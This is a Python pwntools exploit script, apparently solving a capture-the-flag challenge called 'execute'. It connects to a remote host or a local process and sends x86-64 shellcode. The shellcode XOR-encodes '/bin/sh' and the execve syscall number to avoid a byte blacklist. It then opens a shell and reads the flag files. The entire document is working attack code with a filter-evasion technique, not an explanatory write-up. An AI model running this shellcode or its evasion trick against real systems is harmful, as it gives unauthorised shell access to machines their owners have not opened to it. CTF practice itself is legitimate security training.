#!/usr/bin/env python3

from pwn import *

exe = ELF('execute', checksec=False)
# libc = ELF('', checksec=False)
context.binary = exe
context.terminal = [
    '/mnt/c/Windows/System32/cmd.exe', '/c', 'start', 'wt.exe', '-w', 
    '0', 'split-pane','-d', '.', 'wsl.exe','-d', 'Parrot', 'bash', '-c'
]

info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        b* main + 174

        c
        ''')
        input()


if args.REMOTE:
    p = remote('154.57.164.67', 44923)
else:
    p = process([exe.path])
GDB()

blacklist = b"\x3b\x54\x62\x69\x6e\x73\x68\xf6\xd2\xc0\x5f\xc9\x66\x6c\x61\x67"
shellcode = b"\x48\xbf\xd0\x9d\x96\x91\xd0\x8c\x97\xff\x48\x83\xf7\xff\x57\x48\x89\xe7\x50\x48\x89\xc6\x48\x89\xc2\xb8\x3a\x00\x00\x00\x48\x83\xf0\x01\x0f\x05"

assert all(byte not in shellcode for byte in blacklist), "Shellcode contains blacklisted bytes"

sla(b'everything\n', shellcode)

sl(b'cat flag*')

p.interactive()
